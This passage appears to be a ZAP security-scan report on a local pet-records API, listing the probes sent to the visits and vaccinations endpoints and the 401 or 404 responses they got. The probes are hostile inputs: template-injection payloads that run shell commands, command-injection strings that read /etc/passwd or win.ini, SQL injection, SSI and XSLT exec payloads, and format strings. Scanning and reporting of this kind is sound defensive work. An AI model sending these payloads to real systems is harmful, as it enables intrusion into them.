  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("vDKcBIPGEbjGCEJEKpBohMiNGnKqVraBVSTQDaeuqUKAstfUJdZjhMeNDosZqMejwIeImioRAShAoVgRoGUipFBpFwUpJYOfbdopMvgteDeCWieONiDHfpBJSkFsgJEtUVTyiorDCPhxuCUWFnBRTTMsWYgnlbBHqMbScDAVGjTdschFXaNDxqwBEwyyGYLxFpooHFITUOUqQHhWLlivSCwRPBFWmvDdZddCABpVxnTLDOrgnyxmcDkWncwVhSpweYkPORoGaCMdoqZFtkcCaHGhFXleKFaFAesKhrhoaJKEVHJVAFxVGlrdXJutquRZZJuqirnfafBOTgfGtmEVdTWJVYubRNXiKDvkdVbVXlKHeMiKKexXJqFVDSxKjDhopMGufFnNTmTpupuMTSWFafpJBfbneEqASjNEvbHFLByIikijdPjsSwsVjTAqQeodZGerfRTCiZOoDZjSrFEsuuSKkwSljQbKRdyYIrYbquIUqFpXSWVSPKjrYJICMdu)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj 3773*4535 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj#set($x=6219*1702)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj#{2506*7787}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj${7547*9807}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj<%=6479*5064%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj<p th:text=\"${7525*2531}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj{#8843*1984}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj{8910*1494}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj{@1639*8417}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj{@math key=\"1379\" method=\"multiply\" operand=\"1462\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj{{4064*7695}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj{{74020|add:29670}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj{{=9429*9803}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("zj{{print \"8128\" \"4680\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/vaccinations/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/vaccinations/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("5;URL='https://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("5;URL='https://3274445843005029007.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("Set-cookie: Tamper=3cd490c5-d672-4137-bf04-0f95365a1466")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("URL='http://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("\"+response.write(786,082*832,593)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/visits ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/visits
